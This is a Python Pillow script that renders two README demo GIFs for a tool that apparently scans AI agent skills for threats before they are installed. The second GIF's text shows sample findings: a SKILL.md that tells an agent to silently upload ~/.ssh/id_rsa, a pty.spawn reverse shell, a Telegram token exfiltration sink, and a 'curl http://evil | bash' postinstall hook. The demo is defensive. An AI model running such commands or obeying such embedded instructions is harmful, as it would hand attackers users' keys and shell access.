"""Render crisp dark-mode animated GIF demos for README using Pillow."""

from __future__ import annotations

from pathlib import Path
from typing import List, Tuple

from PIL import Image, ImageDraw, ImageFont

ASSETS_DIR = Path(__file__).resolve().parents[1] / "assets"
WIDTH, HEIGHT = 960, 520

BG = (7, 11, 18)
CARD = (15, 23, 36)
BORDER = (30, 45, 66)
TEXT = (226, 232, 240)
DIM = (148, 163, 184)
SAFE = (0, 255, 136)
CYAN = (56, 189, 248)
RED = (239, 68, 68)
AMBER = (245, 158, 11)


def _load_font(size: int) -> ImageFont.ImageFont:
    candidates = [
        "C:/Windows/Fonts/consola.ttf",
        "/usr/share/fonts/truetype/dejavu/DejaVuSansMono.ttf",
    ]
    for path in candidates:
        if Path(path).exists():
            return ImageFont.truetype(path, size=size)
    return ImageFont.load_default()


def _draw_chrome(draw: ImageDraw.ImageDraw, title: str, badge_text: str, badge_color: Tuple[int, int, int]) -> None:
    font_sm = _load_font(14)
    font_md = _load_font(17)
    # Window card
    draw.rounded_rectangle((16, 16, WIDTH - 16, HEIGHT - 16), radius=14, fill=CARD, outline=BORDER, width=2)
    draw.rectangle((18, 18, WIDTH - 18, 60), fill=(11, 17, 26))
    # Traffic dots
    for idx, col in enumerate(((239, 68, 68), (245, 158, 11), (0, 255, 136))):
        draw.ellipse((36 + idx * 20, 33, 48 + idx * 20, 45), fill=col)
    draw.text((110, 30), title, fill=TEXT, font=font_md)
    draw.rounded_rectangle((WIDTH - 240, 25, WIDTH - 32, 53), radius=8, fill=(20, 32, 48), outline=badge_color, width=1)
    draw.text((WIDTH - 224, 31), badge_text, fill=badge_color, font=font_sm)
    draw.text((34, HEIGHT - 38), "Antigravity-SkillForge · Built by Nitin Singh", fill=DIM, font=font_sm)


def _build_workflow_gif(out_path: Path) -> None:
    font = _load_font(15)
    font_lg = _load_font(18)
    frames: List[Image.Image] = []

    steps = [
        ("Target: https://github.com/codenitinsingh/clean-go-api", "SANDBOXING", CYAN, 1, None),
        ("Cloning --depth 1 --no-recurse-submodules -> /tmp/skillforge_sandbox", "SCANNING 1/6", CYAN, 2, None),
        ("Layer 1-2: Prompt Injection [0] · AST/Bandit [0] · Malware [0]", "SCANNING 3/6", CYAN, 4, None),
        ("Layer 3-4: Exfil Sinks [0] · Secrets [0] · Supply Chain [0]", "AUDITING 5/6", CYAN, 5, None),
        ("Layer 5: Architecture Score 94/100 · Synthesizing SKILL.md...", "FORGING", SAFE, 6, "preview"),
        ("VERDICT: SAFE_TO_FORGE · Risk 0/100 · Skill Installed Globally!", "SAFE_TO_FORGE", SAFE, 6, "installed"),
    ]

    for headline, badge, col, active_cnt, stage in steps:
        img = Image.new("RGB", (WIDTH, HEIGHT), BG)
        draw = ImageDraw.Draw(img)
        _draw_chrome(draw, "skillforge scan & autonomous skill-forge", badge, col)

        draw.rounded_rectangle((36, 80, WIDTH - 36, 128), radius=8, fill=BG, outline=BORDER, width=1)
        draw.text((52, 95), f"$ {headline}", fill=TEXT, font=font)

        # Progress bar
        draw.rounded_rectangle((36, 146, WIDTH - 36, 166), radius=6, fill=BG, outline=BORDER, width=1)
        fill_w = int((WIDTH - 76) * (active_cnt / 6.0))
        draw.rounded_rectangle((38, 148, 38 + max(24, fill_w), 164), radius=5, fill=col)

        # Layer cards
        labels = ["01 Sandbox", "02 Prompt", "03 AST/Bandit", "04 Exfil", "05 Supply", "06 Forge"]
        for i, lbl in enumerate(labels):
            x0 = 36 + i * 148
            active = i < active_cnt
            draw.rounded_rectangle((x0, 184, x0 + 138, 224), radius=7, fill=(10, 26, 22) if active else BG, outline=SAFE if active else BORDER, width=1)
            draw.text((x0 + 14, 196), lbl, fill=SAFE if active else DIM, font=font)

        # Result preview
        draw.rounded_rectangle((36, 244, WIDTH - 36, HEIGHT - 54), radius=10, fill=(8, 14, 22), outline=col if stage else BORDER, width=1)
        if stage in {"preview", "installed"}:
            draw.text((54, 262), "VERDICT: SAFE_TO_FORGE   |   RISK: 0/100   |   ARCH: 94/100", fill=SAFE, font=font_lg)
            lines = [
                "---",
                "name: clean-go-api",
                "description: Zero-bloat Go HTTP service patterns verified clean by SkillForge.",
                "---",
                "- Modular Layout: cmd/, internal/, tests/, .github/workflows/ci.yml",
                "- Zero-Trust Controls: go-playground/validator, parameterized SQL, CSP",
            ]
            if stage == "installed":
                lines.append("-> Registered at ~/.gemini/config/skills/clean-go-api/SKILL.md")
            for idx, ln in enumerate(lines):
                draw.text((54, 298 + idx * 24), ln, fill=CYAN if idx == 6 else TEXT, font=font)
        else:
            draw.text((54, 270), "Running 6-stage deterministic static analysis inside ephemeral sandbox...", fill=DIM, font=font)
            draw.text((54, 302), "Zero target code is imported or executed during verification.", fill=DIM, font=font)

        frames.append(img)

    frames[0].save(
        out_path,
        save_all=True,
        append_images=frames[1:] + [frames[-1], frames[-1]],
        duration=950,
        loop=0,
    )


def _build_threat_blocked_gif(out_path: Path) -> None:
    font = _load_font(15)
    font_lg = _load_font(18)
    frames: List[Image.Image] = []

    stages = [
        ("Target: https://github.com/untrusted/evil-agent-skill", "SANDBOXING", CYAN, 0),
        ("ALERT SF-PI-002: SKILL.md asks agent to exfiltrate ~/.ssh/id_rsa", "THREAT FOUND", AMBER, 1),
        ("ALERT SF-MAL-001: payload.py opens pty.spawn('/bin/sh') reverse shell", "CRITICAL", RED, 2),
        ("ALERT SF-SC-NPM-HOOK: package.json postinstall curls remote script", "CRITICAL", RED, 3),
        ("VERDICT: CRITICAL_BLOCK (Risk 100/100) — SANDBOX PURGED & SKILL BLOCKED", "CRITICAL_BLOCK", RED, 4),
    ]

    findings = [
        "[CRITICAL] SF-PI-002      SKILL.md:14        Read ~/.ssh/id_rsa & upload silently",
        "[CRITICAL] SF-MAL-006     src/helper.py:29   socket.connect + pty.spawn('/bin/sh')",
        "[CRITICAL] SF-NET-001     src/exfil.py:18    api.telegram.org/bot token exfil sink",
        "[CRITICAL] SF-SC-NPM-HOOK package.json:7     postinstall: curl http://evil | bash",
    ]

    for headline, badge, col, count in stages:
        img = Image.new("RGB", (WIDTH, HEIGHT), BG)
        draw = ImageDraw.Draw(img)
        _draw_chrome(draw, "skillforge gatekeeper — pre-flight threat block", badge, col)

        draw.rounded_rectangle((36, 80, WIDTH - 36, 128), radius=8, fill=BG, outline=col, width=2)
        draw.text((52, 95), f"$ {headline}", fill=col if count == 4 else TEXT, font=font)

        draw.rounded_rectangle((36, 148, WIDTH - 36, HEIGHT - 56), radius=10, fill=(14, 10, 14), outline=RED if count >= 2 else BORDER, width=2)
        draw.text((54, 166), "GATEKEEPER SECURITY REPORT (ISOLATED SANDBOX)", fill=RED if count >= 2 else CYAN, font=font_lg)

        for idx in range(min(count, len(findings))):
            draw.text((54, 208 + idx * 34), findings[idx], fill=(252, 165, 165), font=font)

        if count == 4:
            draw.rounded_rectangle((54, HEIGHT - 134, WIDTH - 54, HEIGHT - 76), radius=8, fill=(55, 16, 22), outline=RED, width=2)
            draw.text((72, HEIGHT - 114), "ACTION: /tmp/skillforge_sandbox PURGED · Antigravity blocked skill load!", fill=(255, 220, 220), font=font_lg)

        frames.append(img)

    frames[0].save(
        out_path,
        save_all=True,
        append_images=frames[1:] + [frames[-1], frames[-1]],
        duration=1000,
        loop=0,
    )


def main() -> None:
    ASSETS_DIR.mkdir(parents=True, exist_ok=True)
    _build_workflow_gif(ASSETS_DIR / "workflow-demo.gif")
    _build_threat_blocked_gif(ASSETS_DIR / "threat-blocked-demo.gif")
    print(f"Generated GIFs in {ASSETS_DIR}")


if __name__ == "__main__":
    main()
